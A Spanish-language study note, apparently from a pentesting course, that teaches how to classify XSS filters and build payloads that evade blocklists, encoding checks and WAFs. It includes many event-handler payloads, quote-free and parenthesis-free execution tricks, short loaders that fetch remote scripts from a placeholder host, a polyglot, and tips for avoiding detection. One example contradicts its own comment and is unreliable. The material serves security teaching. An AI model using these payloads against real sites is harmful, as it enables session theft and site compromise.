---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Identificar qué clase de filtro tienes delante y construir el payload equivalente que lo atraviesa sin perder validez para el navegador"
Fecha de actualización: 2026-12-11
Nota previa: "[[06 - Blind XSS]]"
Nota siguiente: "[[08 - Herramientas para XSS]]"
Area: "[[XSS.base|XSS]]"
---
Un payload reflejado no es un payload ejecutado. Entre el reflejo y la ejecución hay dos obstáculos: el [[04 - Contextos de inyección y el parser HTML|contexto]] —ya resuelto— y los **filtros**. <mark style="background: #ADCCFFA6;">Evadir no es probar más payloads: es identificar qué clase de filtro tienes delante y construir el equivalente que lo atraviesa sin dejar de ser válido para el navegador</mark>.

# Primero: clasificar el filtro

Cada clase se rompe de una forma distinta, así que gastar payloads antes de clasificar es tirarlos. Con el canario de caracteres de [[05 - Descubrimiento de XSS|descubrimiento]] ya tienes los datos; la lectura es esta:

| Observación | Clase de filtro | Cómo se rompe |
| - | - | - |
| El carácter vuelve como `&lt;`, `&quot;` | **Codificación de salida** | No se rompe en ese contexto. Busca otro reflejo o otro contexto |
| El carácter **desaparece** de la respuesta | **Blocklist que elimina** | <mark style="background: #FFB86CA6;">Anidamiento</mark>: deja que al borrar se reconstruya |
| La respuesta trae un mensaje de error de la app | **Blocklist que rechaza** | Ofuscación: mismo efecto, otra cadena |
| El HTML vuelve **reestructurado** (etiquetas movidas, atributos reordenados) | **Sanitizador** (DOMPurify y similares) | `mXSS` — ver [[06 - Evasión de filtros XSS y ofuscación]] |
| `403`/`406`/página de bloqueo con un request ID | **WAF** | Diferenciación de parser, vectores poco firmados |

<mark style="background: #8000E1A6;">La distinción entre "elimina" y "rechaza" es la más rentable y casi nadie la comprueba</mark>: si el filtro *elimina* la cadena `script` una sola vez y sin recursión, el payload se reconstruye solo al pasar por él.

```html
<!-- El filtro borra el <script> interior y lo que queda es <script>alert(1)</script> -->
<scr<script>ipt>alert(1)</scr</script>ipt>
```

# Romper blocklists

La debilidad estructural de una blocklist es que enumera lo prohibido en vez de validar lo permitido, y el espacio de lo permitido es infinito.

**Mayúsculas y minúsculas.** Los nombres de etiqueta y de atributo en HTML son *case-insensitive*; muchos filtros comparan en minúsculas:

```html
<ScRiPt>alert(1)</ScRiPt>
<img src=x OnErRoR=alert(1)>
```

**Separadores alternativos.** Donde el parser espera un espacio, acepta `/`, tabulador (`%09`), salto de línea (`%0a`), retorno (`%0d`) y form feed (`%0c`):

```html
<svg/onload=alert(1)>
<img%0Asrc=x%0Aonerror=alert(1)>
<script/src=//x.yz/a></script>
```

**Etiquetas y eventos fuera del catálogo.** Las firmas se escribieron para `img`/`script` con `onerror`/`onload`. <mark style="background: #FFB8EBA6;">Los vectores que disparan **sin interacción del usuario** y están poco firmados son el oro del tema</mark>:

```html
<svg onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<body onpageshow=alert(1)>
<dialog open onclose=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
```

> [!warning]+ `autofocus onfocus` tiene truco
> `<input autofocus onfocus=alert(1)>` solo dispara si el elemento recibe el foco, y <mark style="background: #FF5582A6;">si hay más de un elemento con `autofocus` en la página, gana el primero</mark> — el tuyo puede no ser ese. Es una causa habitual de "no ejecuta" con un payload perfectamente válido. `<svg onload>` y `<details open ontoggle>` no dependen del foco y son más fiables.

> [!info]+ La referencia viva, no la lista de memoria
> El catálogo de qué etiqueta y qué evento funciona en qué navegador cambia con cada versión. La referencia que hay que consultar —filtrable por etiqueta, evento y navegador— es la [XSS cheat sheet de PortSwigger](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet); el [HTML5 Security Cheatsheet](https://html5sec.org/) de Mario Heiderich cubre vectores específicos de motor. Memorizar cuatro payloads sirve para un lab; para un objetivo real se consulta la tabla.

# Las codificaciones y el modelo de capas

Aquí está el concepto que convierte la ofuscación en algo predecible en lugar de prueba y error. <mark style="background: #ADCCFFA6;">Cada capa del navegador tiene su propio decodificador, y se aplican en un orden fijo</mark>:

```mermaid
flowchart LR
    A["Percent-encoding<br>%3C"] -->|"al resolver la URL"| B["Parser HTML<br>&amp;#x3c; &amp;lt;"]
    B -->|"al parsear el markup"| C["Valor de atributo<br>decodificado"]
    C -->|"si es on* o javascript:"| D["Motor JS<br>\\x3c \\u003c"]
```

La técnica consiste en <mark style="background: #FFB86CA6;">codificar en la capa que el filtro **no** inspecciona pero el navegador **sí** revierte</mark>. Como el filtro suele mirar la cadena cruda tal y como entró por HTTP, y el navegador la decodifica después, hay hueco:

```html
<!-- El filtro busca "javascript:" y ve "javascript&colon;" -->
<a href="javascript&colon;alert&#40;1&#41;">click</a>

<!-- El filtro busca "alert" y ve escapes Unicode que el motor JS resuelve -->
<img src=x onerror="alert(1)">
```

> [!important]+ El límite: dentro de `<script>` no hay entidades
> Como se vio en [[04 - Contextos de inyección y el parser HTML|contextos]], el *script data state* **no** decodifica referencias de carácter. <mark style="background: #FF5582A6;">`<script>alert&#40;1&#41;</script>` no ejecuta nunca</mark>. Las entidades HTML funcionan en atributos de evento y en URLs; dentro de un `<script>` hay que usar escapes de JavaScript (`\x61`, `a`) u otra construcción. Confundir las dos capas es el error que más tiempo hace perder.

Y la **doble codificación** cuando hay dos decodificadores en cadena (un proxy que decodifica y una aplicación que vuelve a decodificar): `%253C` llega como `%3C` al segundo y como `<` al tercero.

# Construir sin los caracteres prohibidos

Cuando el filtro ataca piezas concretas de la sintaxis, hay primitivos de sustitución para cada una.

**Strings sin comillas:**

```javascript
String.fromCharCode(97,108,101,114,116,40,49,41)   // "alert(1)"
/alert(1)/.source                                   // "alert(1)"
`alert(1)`                                          // template literal
atob('YWxlcnQoMSk=')                                // base64
"\x61\x6c\x65\x72\x74(1)"                           // hex
"\141\154\145\162\164(1)"                           // octal
```

Esos strings no hacen nada solos: hay que pasarlos a un **execution sink** que acepte texto:

```javascript
eval('alert(1)')
Function('alert(1)')()
setTimeout('alert(1)')
location='javascript:alert(1)'
```

<mark style="background: #8000E1A6;">Combinando un string ofuscado con un sink, evades cualquier filtro que busque la cadena literal</mark>: `Function(atob('YWxlcnQoMSk='))()` no contiene `alert` en ningún sitio.

**Ejecución sin paréntesis.** El caso que parece imposible y no lo es. El truco canónico usa `throw` para pasar un argumento a una función asignada a `onerror`:

```html
<script>onerror=alert;throw 1337</script>
<svg onload="window.onerror=eval;throw'=alert\x281\x29'">
```

En el primero, `throw` provoca que el navegador invoque `window.onerror` —que ahora es `alert`— con el mensaje de la excepción. Otras vías sin paréntesis:

```html
<svg onload=location=name>              <!-- el payload viaja en window.name -->
<a href=javascript:alert%281%29>x</a>   <!-- paréntesis percent-encoded en la URL -->
<svg onload="Reflect.apply(alert,null,[1])">   <!-- si solo filtran alert( -->
```

La colección de referencia es [XSS without Parentheses](https://github.com/RenwaX23/XSS-Payloads/blob/master/Without-Parentheses.md).

**Payloads cortos**, cuando hay límite de longitud (campos con `VARCHAR` estrecho, parámetros truncados):

```html
<svg onload=eval(name)>        <!-- 23 caracteres; el código real va en window.name -->
<script src=//x.yz></script>   <!-- 28 -->
<base href=//x.yz>             <!-- 18; secuestra las rutas relativas de los scripts -->
```

<mark style="background: #FFB8EBA6;">El patrón de los payloads cortos es el mismo: el payload inyectado es un *cargador*</mark> y el código real vive fuera (en `window.name`, en un script remoto, en la propia URL base).

# Polyglots: para sondear, no para explotar

Un `polyglot` es un payload diseñado para ejecutar en **varios contextos a la vez**, útil cuando no sabes dónde cae tu entrada. El clásico:

```text
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

> [!warning]+ El polyglot es la peor elección como payload final
> Rompe todos los contextos a la vez, lo que significa que <mark style="background: #FF5582A6;">dispara varias firmas de WAF simultáneamente y, si hay CSP con reporting, genera varios informes con tu payload dentro</mark> (ver [[12 - Detección y telemetría de XSS]]). Sirve para confirmar rápido que algo ejecuta en una fase de reconocimiento tolerante al ruido. Para el payload que vas a dejar sembrado, uno a medida del contexto real.

# WAF: la diferenciación de parser

Un WAF comercial no es una blocklist ingenua: combina firmas, puntuación y a veces clasificación estadística. Pero sigue inspeccionando **bytes**, y <mark style="background: #ADCCFFA6;">su modelo del HTML nunca coincide exactamente con el del navegador</mark>. Ahí está la grieta: construir algo que el WAF parsee de una forma y el navegador de otra.

La metodología es de caja negra y sistemática:

1. **Aísla qué dispara el bloqueo** enviando un elemento por petición: primero `<`, luego `<a`, luego `<a href`, luego el evento. Cambiar varias cosas a la vez te deja sin saber cuál saltó.
2. **Determina el alcance**: ¿bloquea la etiqueta, el nombre del evento, el `=`, la palabra `alert`? Esa es la firma.
3. **Construye el equivalente** que no la contiene: otro evento, otro separador, otra capa de codificación, otro sink.

```html
<!-- Punto de partida contra firmas escritas para onerror/onload con espacio -->
<svg/onload=alert(1)>
<details ontoggle=alert(1) open>
<body onbeforetoggle=alert(1) style="display:block">
```

> [!important]+ Cada bypass gastado a ciegas te acerca a un baneo
> Igual que en la [[03 - Identificación de filtros y defensas|identificación de filtros de command injection]], pulverizar variantes contra un WAF gana *rate limits*, baneos de IP y —si hay CSP con `report-to`— un expediente en el SIEM del cliente con tu metodología dentro. Clasifica primero, prueba después, y con el mínimo número de peticiones.

La evasión contra sanitizadores (`mXSS`, bypasses de `DOMPurify`), los WAF comerciales en detalle y la ofuscación artesanal están en [[06 - Evasión de filtros XSS y ofuscación]] del nivel avanzado. El siguiente paso aquí es automatizar el descubrimiento y la validación: [[08 - Herramientas para XSS]].

> [!info]+ Fuentes de referencia
> - [PortSwigger XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) — etiquetas y eventos filtrables por navegador; la referencia viva más usada.
> - [HTML5 Security Cheatsheet](https://html5sec.org/) (Mario Heiderich) — vectores específicos de motor.
> - [OWASP — XSS Filter Evasion Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html) — catálogo histórico de bypass.
> - [XSS without Parentheses](https://github.com/RenwaX23/XSS-Payloads/blob/master/Without-Parentheses.md) (Renwa) · [PayloadsAllTheThings — XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
